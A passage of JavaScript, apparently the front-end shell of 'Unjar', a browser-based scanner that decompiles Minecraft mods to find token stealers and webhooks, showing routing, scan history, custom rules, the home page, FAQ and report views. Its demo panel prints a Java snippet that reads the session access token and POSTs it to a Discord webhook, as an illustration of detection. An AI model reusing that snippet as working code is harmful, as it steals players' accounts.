/* Unjar — application shell: routing, scanning, report views, reference pages. */
(function () {
  'use strict';
  const { h, $, $$, clear, icon, fmtBytes, fmtNum, dots, simple, ago, toast, copy, copyBtn, modal, confirmModal, download, esc } = UI;
  const VERSION = '1.0';

  // ------------------------------------------------------------------ settings
  const DEFAULTS = { online: true, autoRemap: true, emulate: true, budget: 12, theme: 'dark', history: true, customRules: '' };
  const settings = Object.assign({}, DEFAULTS, JSON.parse(localStorage.getItem('unjar.settings') || '{}'));
  const saveSettings = () => localStorage.setItem('unjar.settings', JSON.stringify(settings));
  const applyTheme = () => { document.documentElement.dataset.theme = settings.theme; };
  applyTheme();

  // ------------------------------------------------------------------ worker api
  let worker = null; let reqId = 0; const pending = new Map(); let progressCb = null;
  function startWorker() {
    worker = new Worker('js/worker.js');
    worker.onmessage = ev => {
      const d = ev.data;
      if (d.progress) { progressCb && progressCb(d); return; }
      const p = pending.get(d.id); if (!p) return; pending.delete(d.id);
      d.ok ? p.res(d.data) : p.rej(Object.assign(new Error(d.data.message), { stack: d.data.stack }));
    };
    worker.onerror = e => { for (const p of pending.values()) p.rej(new Error(e.message || 'Worker crashed')); pending.clear(); };
  }
  startWorker();
  const api = (type, args, transfer) => new Promise((res, rej) => { const id = ++reqId; pending.set(id, { res, rej }); worker.postMessage({ id, type, args }, transfer || []); });

  // ------------------------------------------------------------------ history (IndexedDB)
  const DB = {
    db: null,
    open() { if (this.db) return Promise.resolve(this.db); return new Promise((res, rej) => { const r = indexedDB.open('unjar', 1); r.onupgradeneeded = () => r.result.createObjectStore('scans', { keyPath: 'id' }); r.onsuccess = () => { this.db = r.result; res(this.db); }; r.onerror = () => rej(r.error); }); },
    async tx(mode, fn) { const db = await this.open(); return new Promise((res, rej) => { const t = db.transaction('scans', mode); const s = t.objectStore('scans'); const out = fn(s); t.oncomplete = () => res(out && out.result !== undefined ? out.result : out); t.onerror = () => rej(t.error); }); },
    put(rec) { return this.tx('readwrite', s => s.put(rec)); },
    get(id) { return this.tx('readonly', s => s.get(id)); },
    del(id) { return this.tx('readwrite', s => s.delete(id)); },
    clear() { return this.tx('readwrite', s => s.clear()); },
    all() { return this.tx('readonly', s => s.getAll()); }
  };

  // ------------------------------------------------------------------ state
  const state = { report: null, scanId: null, file: null, code: null, tab: 'overview', bytes: null };
  const app = { api, unzipText, openCode, state };
  window.UnjarApp = app;

  // ------------------------------------------------------------------ chrome
  const main = $('#main');
  function header() {
    const navs = [['#/', 'Scanner'], ['#/rules', 'Rules'], ['#/families', 'Malware families'], ['#/versions', 'Versions'], ['#/docs', 'How it works'], ['#/history', 'History']];
    const led = h('span.led', h('i'), h('span', 'Engine ready'));
    app.led = (txt, cls) => { led.className = 'led' + (cls ? ' ' + cls : ''); led.lastChild.textContent = txt; };
    const sys = h('div.sysbar', h('div.wrap',
      led, h('span.sep'),
      h('span', h('b', String(URules.RULES.length)), ' rules'), h('span', h('b', String(UFamilies.FAMILIES.length)), ' families'),
      h('span.hide-s', 'Minecraft ', h('b', '1.21 → 26.3')), h('span.hide-s', 'Class files ', h('b', 'Java 21 – 25')),
      h('span.sp'), h('span.hide-s', 'Static analysis · nothing leaves this tab')));
    const top = h('header.top', h('div.wrap',
      h('a.brand', { href: '#/' }, UI.raw(UI.I.logo), 'unjar', h('span.ver', 'v' + VERSION)),
      h('nav.nav', navs.map(([href, l]) => h('a', { href, 'data-nav': href }, l))),
      h('div.sp'),
      h('div.top-actions',
        h('button.kbtn', { on: { click: openPalette }, title: 'Command palette' }, icon('search'), h('span.lbl', 'Search or jump to…'), h('span.sp'), h('kbd', 'Ctrl K')),
        h('button.ibtn', { title: 'Open a jar', on: { click: pickFile } }, icon('upload')),
        h('button.ibtn', { title: 'Toggle theme', on: { click: () => { settings.theme = settings.theme === 'dark' ? 'light' : 'dark'; saveSettings(); applyTheme(); } } }, icon('sun')),
        h('button.ibtn', { title: 'Settings', on: { click: openSettings } }, icon('gear')))));
    document.body.prepend(top);
    document.body.prepend(sys);
    navInd = UMotion.indicator($('.nav'), 'a.on');
    window.addEventListener('resize', () => navInd.place(true));
    if (document.fonts) document.fonts.ready.then(() => navInd.place(true));
  }
  let navInd = null;
  function markNav() { const r = '#/' + (location.hash.replace(/^#\/?/, '').split('/')[0] || ''); $$('.nav a').forEach(a => a.classList.toggle('on', a.dataset.nav === r || (r === '#/report' && a.dataset.nav === '#/'))); navInd && navInd.place(); }
  function footer() {
    return h('footer.foot', h('div.wrap',
      h('div', h('div.brand', { style: { marginBottom: '10px' } }, UI.raw(UI.I.logo), 'unjar'), h('div', 'Static analysis for Minecraft mods. Runs entirely in your browser.')),
      h('div.sp'),
      h('div', { style: { display: 'flex', gap: '40px', flexWrap: 'wrap' } },
        h('div', h('div.label', { style: { marginBottom: '10px' } }, 'Reference'), h('div', h('a.u', { href: '#/rules' }, 'Detection rules')), h('div', h('a.u', { href: '#/families' }, 'Malware families')), h('div', h('a.u', { href: '#/versions' }, 'Version support'))),
        h('div', h('div.label', { style: { marginBottom: '10px' } }, 'About'), h('div', h('a.u', { href: '#/docs' }, 'How it works')), h('div', h('a.u', { href: '#/docs/privacy' }, 'Privacy')), h('div', h('a.u', { href: '#/docs/limits' }, 'Limitations'))),
        h('div', { style: { maxWidth: '300px' } }, h('div.label', { style: { marginBottom: '10px' } }, 'Disclaimer'), 'A clean result is not a guarantee. Unjar reads code, it does not run it, and new malware can look like nothing it has seen. Only install mods from sources you trust.')),
      h('div.colophon', h('span', 'Unjar v' + VERSION), h('span', 'Set in IBM Plex Sans & Mono'), h('span', 'No cookies, no analytics'), h('span', 'One static folder, no build step'))));
  }

  // ------------------------------------------------------------------ files
  function pickFile() {
    const inp = h('input', { type: 'file', accept: '.jar,.zip,.class,.litemod,.mrpack', on: { change: () => inp.files[0] && scanFile(inp.files[0]) } });
    inp.click();
  }
  async function unzipText(buf, re) {
    const z = await import_zip(); const archive = z.open(buf);
    const e = archive.entries.find(e => re.test(e.name)); if (!e) throw new Error('No mapping file inside the jar');
    return new TextDecoder().decode(await e.read());
  }
  let zipLoaded = null;
  function import_zip() { if (window.UZip) return Promise.resolve(window.UZip); if (!zipLoaded) zipLoaded = new Promise((res, rej) => { const s = h('script', { src: 'js/zip.js', on: { load: () => res(window.UZip), error: rej } }); document.head.appendChild(s); }); return zipLoaded; }

  async function scanFile(file, fromHistory) {
    if (file.size > 512 * 1024 * 1024) { toast('That file is over 512 MB', true); return; }
    const buf = new Uint8Array(await file.arrayBuffer());
    return scanBytes(buf, file.name, fromHistory);
  }
  async function scanBytes(buf, name, fromHistory) {
    location.hash = '#/scan';
    const scanId = 's' + Date.now();
    const view = renderScanning(name, buf.length);
    const log = [];
    app.led && app.led('Analysing', 'busy');
    progressCb = d => {
      if (d.scanId !== scanId) return;
      if (d.pct != null) view.set(d.pct);
      if (d.msg && log[log.length - 1] !== d.msg) { log.push(d.msg); view.log.appendChild(h('div', h('span.t', ((performance.now() - view.t0) / 1000).toFixed(2).padStart(6, ' ')), ' ', d.msg)); while (view.log.children.length > 22) view.log.firstChild.remove(); }
    };
    if (state.scanId) api('drop', { scanId: state.scanId }).catch(() => {});
    const copyBuf = buf.slice();
    try {
      const report = await api('analyze', { scanId, name, buffer: copyBuf.buffer, opts: { online: settings.online, emulate: settings.emulate, deepBudgetMs: settings.budget * 1000, autoRemap: settings.autoRemap } }, [copyBuf.buffer]);
      applyCustomRules(report);
      view.set(100); await new Promise(res => setTimeout(res, UMotion.reduced() ? 0 : 260));
      app.led && app.led('Engine ready');
      state.report = report; state.scanId = scanId; state.bytes = buf; state.code = null; state.tab = 'overview'; state.rendered = null;
      if (settings.history && !fromHistory) saveHistory(report, buf).catch(() => {});
      location.hash = '#/report';
      route();
    } catch (e) {
      console.error(e);
      app.led && app.led('Last scan failed', 'err');
      clear(main).appendChild(h('div.scan', h('div.label', 'Scan failed'), h('h2', name), h('p.muted', { style: { marginTop: '14px' } }, e.message), h('div', { style: { marginTop: '24px', display: 'flex', gap: '8px' } }, h('button.btn.pri', { on: { click: pickFile } }, 'Try another file'), h('a.btn', { href: '#/' }, 'Back'))));
    }
  }
  async function trySample() {
    try {
      const resp = await fetch('assets/samples/unjar-sample-webhook.jar');
      if (!resp.ok) throw new Error('HTTP ' + resp.status);
      // fromHistory=true keeps the sample out of scan history
      await scanBytes(new Uint8Array(await resp.arrayBuffer()), 'unjar-sample-webhook.jar', true);
    } catch (e) { toast('Could not load the sample: ' + e.message, true); }
  }
  async function saveHistory(r, buf) {
    const rec = { id: r.hashes.sha256, name: r.file, size: r.size, time: Date.now(), verdict: r.verdict.verdict, score: r.verdict.score, loader: r.meta.loader, modId: r.meta.id, version: r.meta.version, families: r.families.filter(f => !f.partial).map(f => f.name), webhooks: r.iocs.webhooks.length, bytes: buf.length <= 40 * 1024 * 1024 ? buf : null };
    await DB.put(rec);
  }

  function applyCustomRules(report) {
    const lines = (settings.customRules || '').split('\n').map(l => l.trim()).filter(l => l && !l.startsWith('#'));
    for (const l of lines) {
      const m = /^(critical|high|medium|low|info)\s*\|\s*(.+?)\s*\|\s*\/(.+)\/([gimsuy]*)$/i.exec(l);
      if (!m) continue;
      let re; try { re = new RegExp(m[3], m[4].replace('g', '')); } catch (e) { continue; }
      const ev = report.strings.filter(s => re.test(s.value)).slice(0, 20).map(s => ({ value: s.value, locs: s.locs, decrypted: s.decrypted }));
      if (ev.length) report.findings.push({ id: 'custom-' + m[2].toLowerCase().replace(/\W+/g, '-'), sev: m[1].toLowerCase(), cat: 'custom', catName: 'Your rules', title: m[2], desc: 'Matched your custom rule /' + m[3] + '/' + m[4] + '.', fp: 'Defined in Settings.', evidence: ev, custom: true });
    }
    const order = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
    report.findings.sort((a, b) => order[a.sev] - order[b.sev]);
  }

  // ------------------------------------------------------------------ scanning view
  const STAGES = [[20, 'Unpack archive'], [33, 'Parse class files'], [60, 'Trace bytecode'], [81, 'Decrypt and decompile'], [88, 'Nested jars and Modrinth'], [101, 'Match rules and score']];
  function renderScanning(name, size) {
    const bar = h('i', { style: { width: '1%' } });
    const log = h('div.scanlog');
    const pctEl = h('b', '0');
    const t0 = performance.now();
    const rows = STAGES.map(([, l], i) => ({ el: h('div.stage', h('i.bx'), h('span.n', String(i + 1).padStart(2, '0')), h('span.nm', l), h('span.tm', '')), start: null }));
    rows[0].el.classList.add('on'); rows[0].start = t0;
    let shown = 0, target = 0, raf = 0;
    const tick = () => { shown += (target - shown) * 0.18; if (target - shown < 0.4) shown = target; pctEl.textContent = String(Math.floor(shown)); if (shown !== target) raf = requestAnimationFrame(tick); else raf = 0; };
    const set = pct => {
      target = Math.max(target, Math.min(100, pct)); bar.style.width = target + '%';
      if (!raf) raf = requestAnimationFrame(tick);
      const idx = pct >= 100 ? STAGES.length : STAGES.findIndex(([end]) => pct < end);
      rows.forEach((row, i) => {
        if (i < idx && !row.el.classList.contains('done')) { row.el.classList.remove('on'); row.el.classList.add('done'); row.el.lastChild.textContent = (((performance.now() - (row.start || t0)) / 1000).toFixed(2)) + ' s'; if (rows[i + 1]) rows[i + 1].start = performance.now(); }
        if (i === idx && !row.el.classList.contains('on')) { row.el.classList.add('on'); if (!row.start) row.start = performance.now(); }
      });
    };
    clear(main).appendChild(h('div.scan2',
      h('div',
        h('div.label', 'Analysing'), h('h2', name),
        h('div.meta', h('span', fmtBytes(size)), h('span', 'Web Worker'), h('span', 'Nothing is uploaded')),
        h('div.pct', pctEl, h('span', '%')), h('div.bar', bar),
        h('div.stages', rows.map(r => r.el))),
      h('div.term', h('div.term-h', h('span.label', 'Worker log'), h('span.label', new Date().toTimeString().slice(0, 8))), log,
        h('p.dim', { style: { padding: '12px 14px', fontSize: '12px', borderTop: '1px solid var(--line)', margin: 0 } }, 'Large or heavily obfuscated jars can take up to a minute.'))));
    return { bar, log, set, t0 };
  }

  // ------------------------------------------------------------------ home
  function renderHome() {
    const drop = UMotion.crop(h('div.slot', { tabindex: '0', role: 'button', 'aria-label': 'Choose a jar to scan', on: { click: pickFile, keydown: e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); pickFile(); } } } },
      h('div.slot-main', h('div.ico', icon('upload')), h('div', h('div.t1', 'Drop a .jar here, or choose a file'), h('div.t2', 'Mods, plugins, clients and loaders. Up to 512 MB.')), h('button.btn.pri', { on: { click: e => { e.stopPropagation(); pickFile(); } } }, 'Choose file')),
      h('div.slot-foot', h('span', '.jar  .zip  .class  .mrpack'), h('span', 'Paste works too'), h('span', 'Ctrl O'))));
    let dragN = 0;
    drop.addEventListener('dragenter', e => { e.preventDefault(); dragN++; drop.classList.add('over'); });
    drop.addEventListener('dragover', e => e.preventDefault());
    drop.addEventListener('dragleave', () => { if (--dragN <= 0) { dragN = 0; drop.classList.remove('over'); } });
    drop.addEventListener('drop', () => { dragN = 0; drop.classList.remove('over'); });
    const opt = (k, label, title) => h('label.chk', { title }, h('input', { type: 'checkbox', checked: settings[k], on: { change: e => { settings[k] = e.target.checked; saveSettings(); } } }), label);

    const vs = UMeta.MC_VERSIONS;
    const page = h('div',
      h('section.hero.grid-bg', h('div.wrap',
        h('div.hero-l',
          h('div.eyebrow', h('span.label', 'Minecraft mod analyzer'), h('span.ln'), h('span.label', '1.21 → 26.3')),
          h('h1', h('span.l', h('span', 'Open the jar')), h('span.l', h('span', h('em', 'before'), ' Minecraft')), h('span.l', h('span', 'does.'))),
          h('p.lede', 'Unjar decompiles a mod, decrypts its hidden strings and checks it for token stealers, RAT loaders and webhooks, all inside your browser. Nothing is uploaded.'),
          drop,
          h('div.drop-opts', opt('emulate', 'Decrypt obfuscated strings', 'Emulates string decryption methods in a sandbox'), opt('online', 'Verify against Modrinth', 'Sends only the file\'s SHA-1 to api.modrinth.com'), opt('history', 'Keep in history', 'Stored in this browser only')),
          h('div.sample-line', h('span', 'No jar handy?'), h('button.btn.sm', { on: { click: trySample } }, icon('bolt'), 'Scan a sample stealer'), h('span.dim', 'A harmless fake with an encrypted webhook.')),
          h('div.privacy-line', icon('lock'), h('span', 'The file is read with JavaScript on this page. With Modrinth checks on, only its SHA-1 hash leaves your machine.'))),
        h('figure.fig', UMotion.crop(h('div', demoPanel())), h('figcaption', h('b', 'Fig. 1'), h('span', 'A string decryptor in b.class, rebuilt as Java. The webhook never appears in the jar as one string, so a plain text search finds nothing.'))))),
      h('section.strip.rv', h('div.wrap',
        [['Detection rules', URules.RULES.length], ['Malware families', UFamilies.FAMILIES.length], ['Game versions', vs.length], ['Bytecode opcodes decoded', 202], ['Bytes uploaded', 0]].map(([l, v], i) => h('div.cell', h('div.label', l), h('div.big.num', { 'data-count': String(v), 'data-delay': String(i * 90) }, String(v)))))),
      h('section.sec', h('div.wrap',
        h('div.sec-h', h('div', h('span.idx', '01'), h('div.label', { style: { marginTop: '8px' } }, 'Pipeline')), h('div', h('h2', 'Five passes over every class.'), h('p', 'Most scanners grep the jar for strings. Unjar reads the bytecode the way the JVM does, so encrypted strings and split-up webhooks do not get past it.'))),
        h('div.schem.rv', h('i.schem-line'), h('i.schem-pk'), [
          ['01', 'Unpack', 'Reads the zip itself, including tricks that confuse other tools: prepended data, duplicate entries, mismatched headers, nested jars three levels deep.', 'zip · zip64 · nested ×3'],
          ['02', 'Parse', 'Every class file: constant pool, methods, annotations, mixin targets, invokedynamic bootstraps. Malformed classes are reported, not skipped.', 'class files · major 52–69'],
          ['03', 'Emulate', 'A sandboxed bytecode interpreter runs string decryptors and static initialisers with a step budget, recovering XOR, Base64, char-array and table-based strings.', 'sandboxed · step-limited'],
          ['04', 'Decompile', 'Control flow is rebuilt into Java: loops, switches, try/catch, lambdas. Intermediary names are mapped to Yarn so you can read it.', 'Yarn · Tiny · ProGuard · SRG'],
          ['05', 'Match', URules.RULES.length + ' behaviour rules, same-class correlation, family signatures and IOC extraction produce the verdict.', 'score 0–100 · 4 verdicts']
        ].map(([n, t, d, m], i) => cssv(h('div.st2', h('i.node'), h('span.idx', n), h('h4', t), h('p', d), h('div.meta', m)), '--n', i))))),
      h('section.sec', h('div.wrap',
        h('div.sec-h', h('div', h('span.idx', '02'), h('div.label', { style: { marginTop: '8px' } }, 'Features')), h('div', h('h2', 'Built for people who need to know what a mod actually does.'))),
        h('div.index.rv.stg-in', [
          ['code', 'Full decompiler', 'Code tab', 'Readable Java for every class, with bytecode, constant pool and hex views a click away. Download the whole jar as source.'],
          ['branch', 'Deobfuscator', 'Code tab · Deobfuscate', 'Undoes flattened control flow, opaque branches, hidden invokedynamic calls, proxy methods, junk handlers and scrambled numbers. Handles the techniques used by Zelix KlassMaster, Allatori, Skidfuscator, qProtect and Branchlock.'],
          ['key', 'String decryption', 'Strings tab', 'Emulates decryptor methods and <clinit> string tables, then shows the plain text inline, marked as decrypted.'],
          ['hook', 'Webhook detector', 'Webhooks tab', 'Finds Discord, Slack, Guilded and Telegram endpoints, even when they are built from pieces at runtime. Copy them, check if they are live, or delete them.'],
          ['shield', 'Malware family signatures', 'Families tab', 'SilentNet, WeedHack, PussyRAT, the Stargazers loader and fractureiser, with confidence levels and links to the original research.'],
          ['map', 'Yarn & Mojang names', 'Code tab · Names', 'Intermediary names become readable automatically. Fetch exact Yarn for any version, or load Tiny, ProGuard, TSRG or SRG files.'],
          ['layers', 'Version matrix', 'Versions tab', 'Checks declared ranges and class file versions against every release from 1.21 to 26.3, including the Java 25 jump.'],
          ['branch', 'Mixin map', 'Mixins tab', 'Lists every mixin, its targets and injection points, and flags mixins into the session, login or networking code.'],
          ['grid', 'Capability matrix', 'Capabilities tab', 'Network, files, processes, reflection, native code, clipboard and more, with the exact call sites behind each.'],
          ['diff', 'Jar diff', 'Diff tab', 'Compare two versions of a mod to see added classes, new members and new strings. Useful for spotting a trojanised update.']
        ].map(([ic, t, w, d], i) => cssv(h('div.row', h('span.no', String(i + 1).padStart(2, '0')), h('div.tt', icon(ic), t), h('div.dd', d), h('div.wh', w)), '--i', i))))),
      h('section.sec', h('div.wrap',
        h('div.sec-h', h('div', h('span.idx', '03'), h('div.label', { style: { marginTop: '8px' } }, 'Coverage')), h('div', h('h2', 'Every release from 1.21 to 26.3.'), h('p', 'Fabric, Quilt, Forge, NeoForge, Paper, Spigot, Velocity and BungeeCord metadata is understood. 26.1 is the first release Mojang ships unobfuscated and needs Java 25.'))),
        h('div.vline.rv', h('div.vnote', { style: { gridTemplateColumns: 'repeat(' + vs.length + ', 1fr)' } }, h('span.a', { style: { gridColumn: '1 / span ' + vs.filter(v => v.obf).length } }, 'Obfuscated · intermediary → Yarn · Java 21'), h('span', { style: { gridColumn: (vs.filter(v => v.obf).length + 1) + ' / -1' } }, 'Mojang names · Java 25')),
          h('div.vstrip', vs.map((v, i) => cssv(h('div' + (v.obf ? '' : '.unobf'), { title: (v.name ? v.name + ' · ' : '') + 'Java ' + v.java + (v.obf ? ' · obfuscated' : ' · unobfuscated') }, h('div.v', v.v), h('div.j', 'J' + v.java), h('i.bar')), '--i', i)))),
        h('div.vlegend', h('a.u', { href: '#/versions', style: { marginLeft: 'auto' } }, 'Version details')))),
      h('section.sec', h('div.wrap',
        h('div.sec-h', h('div', h('span.idx', '04'), h('div.label', { style: { marginTop: '8px' } }, 'Questions')), h('div', h('h2', 'Before you scan.'))),
        h('div.faq.rv', [
          ['Is my file uploaded anywhere?', 'No. The jar is opened by JavaScript in this tab and analysed in a Web Worker. The optional Modrinth check sends only the SHA-1 hash. Webhook checks and deletes only happen when you press those buttons.'],
          ['Can a clean result be wrong?', 'Yes. Static analysis can miss code that is downloaded later, hidden behind native libraries, or written to look harmless. Treat "clean" as "nothing found", and stick to Modrinth, CurseForge and the developer\'s own pages.'],
          ['Why does a popular mod show findings?', 'Many legitimate mods use networking, reflection or file access. Unjar lists them so you can see them, and the score is lowered when the exact file is an established Modrinth release. The verdict mainly depends on combinations that stealers use, such as reading the session token and posting to a webhook from the same class.'],
          ['What do I do if a mod is malicious?', 'Don\'t run it. If you already did: sign out of Minecraft everywhere (change your Microsoft password), log out of Discord on all devices and change its password, revoke browser sessions, move crypto to a new wallet, and scan the PC. Report the upload to the site that hosted it.'],
          ['What is a webhook and why can I delete it?', 'A Discord webhook is a URL that lets anyone post into a channel. Stealers use them to send your tokens to the attacker. Anyone holding the URL can delete it, which cuts that copy of the stealer off. Unjar asks before it sends the delete request.'],
          ['Is there something safe to try it on?', 'Yes: use "Scan a sample stealer" at the top of this page. It is a fake mod made for Unjar that hides a Discord webhook behind XOR encryption, reads the session token by reflection and contains a Defender-exclusion command. It has no entrypoints and its code is switched off, so it does nothing if run.'],
          ['Does it handle obfuscated mods?', 'Renamed classes are fine. Unjar decrypts strings (XOR, Base64, AES, DES, Blowfish, Allatori- and ZKM-style keys), restores flattened control flow, resolves calls hidden behind invokedynamic and replaces destroyed names with descriptive ones. Custom protectors can still defeat parts of it, and Java-to-native protectors such as JNIC are detected but their code cannot be read.']
        ].map(([q, a], i) => h('details', h('summary', h('span.idx', String(i + 1).padStart(2, '0')), q), h('div.a', a)))))),
      footer());
    clear(main).appendChild(page);
    page.querySelectorAll('.sec-h').forEach(e => e.classList.add('rv'));
    UMotion.observe(page);
  }
  function cssv(el, k, v) { el.style.setProperty(k, v); return el; }

  // live demo panel on the home page
  function demoPanel() {
    const byte = ['getstatic     a/b.z : [Ljava/lang/String;', 'iconst_0', 'aaload', 'bipush        23', 'invokestatic  a/b.d(Ljava/lang/String;I)', 'astore_1', 'new           java/net/URL', 'dup', 'aload_1', 'invokespecial java/net/URL.<init>', 'invokevirtual java/net/URL.openConnection', 'checkcast     java/net/HttpURLConnection', 'astore_2', 'invokestatic  net/minecraft/class_310.method_1551', 'invokevirtual net/minecraft/class_310.method_1548', 'invokevirtual net/minecraft/class_320.method_1674', 'astore_3'];
    const java = ['public static void send() throws Exception {', '    String url = "https://discord.com/api/webhooks/1190…/7Fq…"; // emulated b.d', '    HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();', '    c.setRequestMethod("POST");', '    c.setDoOutput(true);', '    String token = MinecraftClient.getInstance()', '            .getSession().getAccessToken();', '    c.getOutputStream().write(("{\\"content\\":\\"" + token + "\\"}").getBytes());', '}'];
    const colA = h('div.demo-col'), colB = h('div.demo-col');
    const alert = h('div.demo-alert', h('span.dim', 'Waiting for input'), h('span.caret'));
    const stats = [['Classes', '0'], ['Decrypted', '0'], ['Findings', '0'], ['Score', '—']].map(([l, v]) => { const val = h('div.v', v); return { el: h('div', h('div.label', l), val), val }; });
    const panel = h('div.demo', h('div.demo-h', h('span.file', 'b.class'), h('span.dim.mono', { style: { fontSize: '11px' } }, '→ b.java'), h('span.sp'), h('span.label', 'live')),
      h('div.demo-tabs', h('span.on', 'Java'), h('span', 'Bytecode'), h('span', 'Constant pool'), h('span', 'Hex')),
      h('div.demo-body', colA, colB), alert, h('div.demo-foot', stats.map(s => s.el)));
    const hl = UHL.java(java.join('\n'));
    let timer = null;
    const run = () => {
      clear(colA); clear(colB); clear(alert).append(h('span.dim', 'Decompiling b.class'), h('span.caret'));
      stats.forEach((s, i) => s.val.textContent = i === 3 ? '—' : '0');
      let i = 0;
      const step = () => {
        if (!document.body.contains(panel)) return;
        if (i < byte.length) { colA.appendChild(h('span.ln' + (i === byte.length - 1 ? '' : ''), { html: UHL.bytecode(byte[i])[0] })); stats[0].val.textContent = String(Math.min(48, 3 * i)); }
        if (i >= 4 && i - 4 < hl.length) {
          const k = i - 4; const ln = h('span.ln', { html: hl[k] || ' ' }); colB.appendChild(ln);
          if (k === 1) { ln.classList.add('hl'); stats[1].val.textContent = '14'; }
          if (k === 6) { stats[2].val.textContent = '6'; }
        }
        i++;
        if (i < Math.max(byte.length, hl.length + 4)) timer = setTimeout(step, 150);
        else {
          stats[3].val.textContent = '99'; stats[3].val.style.color = 'var(--crit)';
          clear(alert).append(h('span.sev.critical', 'Webhook'), h('span.u', 'discord.com/api/webhooks/1190…  ·  decrypted from a XOR table'));
          timer = setTimeout(run, 6500);
        }
      };
      step();
    };
    setTimeout(run, 400);
    return panel;
  }

  // ------------------------------------------------------------------ report
  const TABS = [
    ['overview', 'Overview'], ['findings', 'Findings'], ['families', 'Families'], ['webhooks', 'Webhooks'], ['network', 'Network'], ['strings', 'Strings'], ['code', 'Code'],
    ['mixins', 'Mixins'], ['capabilities', 'Capabilities'], ['archive', 'Archive'], ['versions', 'Versions'], ['metadata', 'Metadata'], ['diff', 'Diff']
  ];
  const VERDICT_TEXT = {
    malicious: ['Malicious', 'Unjar found behaviour that matches malware. Do not run this file.'],
    suspicious: ['Suspicious', 'Risky behaviour that legitimate mods rarely need. Read the findings before using it.'],
    review: ['Worth a look', 'Nothing clearly malicious, but some capabilities deserve a glance.'],
    clean: ['No threats found', 'No malicious behaviour detected. This is not a guarantee.']
  };
  function tabCount(r, k) {
    switch (k) {
      case 'findings': return { n: r.findings.filter(f => f.sev !== 'info').length, alert: r.findings.some(f => f.sev === 'critical') };
      case 'families': { const n = r.families.filter(f => !f.partial).length; return n ? { n, alert: true } : null; }
      case 'webhooks': return r.iocs.webhooks.length ? { n: r.iocs.webhooks.length, alert: true } : null;
      case 'network': { const n = r.iocs.urls.length + r.iocs.ips.length; return n ? { n } : null; }
      case 'strings': return { n: r.strings.length };
      case 'mixins': return r.mixins.length ? { n: r.mixins.length } : null;
      case 'archive': return { n: r.entries.length };
    }
    return null;
  }

  function renderReport(tab) {
    const r = state.report;
    if (!r) { location.hash = '#/'; return; }
    state.tab = TABS.some(t => t[0] === tab) ? tab : 'overview';
    if (state.rendered === r && $('#tabbody')) { switchTab(r); return; }
    const v = r.verdict; const [vword, vsum] = VERDICT_TEXT[v.verdict];
    const m = r.meta;
    const iconBox = h('div.rh-icon', icon('jar'));
    if (r.iconPath) api('entry', { scanId: state.scanId, path: r.iconPath }).then(b => { clear(iconBox).appendChild(h('img', { src: URL.createObjectURL(new Blob([b], { type: 'image/png' })), alt: '' })); }).catch(() => {});
    const tabs = h('div.tabs', { role: 'tablist' }, TABS.map(([k, l], i) => { const c = tabCount(r, k); return h('button', { role: 'tab', 'data-tab': k, title: i < 9 ? 'Shortcut: ' + (i + 1) : '', on: { click: () => { location.hash = '#/report/' + k; } } }, l, c ? h('span.n' + (c.alert ? '.alert' : ''), fmtNum(c.n)) : null); }));
    const exportBtn = h('button.btn.sm', { on: { click: e => exportMenu(e.currentTarget) } }, icon('down'), 'Export');
    const crit = r.findings.filter(f => f.sev === 'critical').length;
    const risky = r.findings.filter(f => f.sev !== 'info').length;
    const fam = r.families.filter(f => !f.partial).length;
    const fact = (n, label, tab, cls) => h('a' + (cls && n ? '.' + cls : ''), { href: '#/report/' + tab }, h('b', String(n)), ' ' + label);
    const scoreEl = h('b', { 'data-count': String(v.score), 'data-dur': '1300' }, String(v.score));
    const head = h('div.rep-head', h('div.wrap',
      h('div.rh-top',
        h('div.rh-file', iconBox, h('div', { style: { minWidth: 0 } },
          h('div.rh-name', m.name && m.name !== r.file ? m.name : r.file),
          h('div.rh-sub',
            h('span.mono', r.file), h('span', fmtBytes(r.size)),
            m.loader ? h('span', loaderName(m.loaders.length ? m.loaders.join(' + ') : m.loader)) : null,
            m.version ? h('span', 'v' + m.version) : null,
            r.versions.maxJava ? h('span', 'Java ' + r.versions.maxJava) : null,
            h('span.mono', { title: 'SHA-256' }, r.hashes.sha256.slice(0, 16) + '…', copyBtn(r.hashes.sha256, null, '.xs.ghost'))))),
        h('div.rh-actions', h('button.btn.sm', { on: { click: pickFile } }, icon('upload'), 'Scan another'), exportBtn)),
      h('div.vd2.v-' + v.verdict,
        h('div.vd2-l', h('div', h('div.label', 'Verdict'), h('div.vd2-word', { style: { marginTop: '8px' } }, vword)), h('div.vd2-score', scoreEl, h('span', '/ 100'))),
        h('div.vd2-r', UMotion.gauge(v.score, v.verdict), h('div.vd2-sum', verdictSentence(r, vsum)),
          h('div.vd2-facts', fact(crit, 'critical', 'findings', 'crit'), fact(risky, 'findings', 'findings'), fact(r.iocs.webhooks.length, r.iocs.webhooks.length === 1 ? 'webhook' : 'webhooks', 'webhooks', 'crit'), fact(fam, fam === 1 ? 'family match' : 'family matches', 'families', 'crit'), fact(r.stats.decrypted, 'decrypted', 'strings'), h('span', !r.modrinth ? 'Modrinth not checked' : r.modrinth.found ? 'On Modrinth' : r.modrinth.error ? 'Modrinth unreachable' : 'Not on Modrinth'))))));
    const tbId = h('div.tb-id.v-' + v.verdict, h('i'), h('span', m.name || r.file));
    const tabbar = h('div.tabbar', h('div.wrap', tbId, tabs));
    const body = h('div.rep-body', h('div.wrap', h('div#tabbody')));
    clear(main).append(head, tabbar, body);
    state.rendered = r;
    state.tabInd = UMotion.indicator(tabs, 'button.on');
    if (state.stuckOff) state.stuckOff();
    const onScroll = () => tabbar.classList.toggle('stuck', tabbar.getBoundingClientRect().top <= 53 && window.scrollY > 40);
    window.addEventListener('scroll', onScroll, { passive: true });
    state.stuckOff = () => window.removeEventListener('scroll', onScroll);
    UMotion.fireCounts(head);
    switchTab(r, true);
  }
  function switchTab(r, first) {
    const tabs = $('.tabbar .tabs');
    tabs.querySelectorAll('button').forEach(b => b.classList.toggle('on', b.dataset.tab === state.tab));
    const on = tabs.querySelector('button.on');
    state.tabInd.place(first);
    if (on && !first) { const tl = tabs.getBoundingClientRect(), bl = on.getBoundingClientRect(); if (bl.left < tl.left || bl.right > tl.right) on.scrollIntoView({ block: 'nearest', inline: 'center', behavior: 'smooth' }); }
    const old = $('#tabbody'); const tb = h('div#tabbody');
    old.replaceWith(tb);
    if (!first) {
      const bar = $('.tabbar'); const y = bar.getBoundingClientRect().top + window.scrollY - 52;
      if (window.scrollY > y) window.scrollTo(0, y);
    }
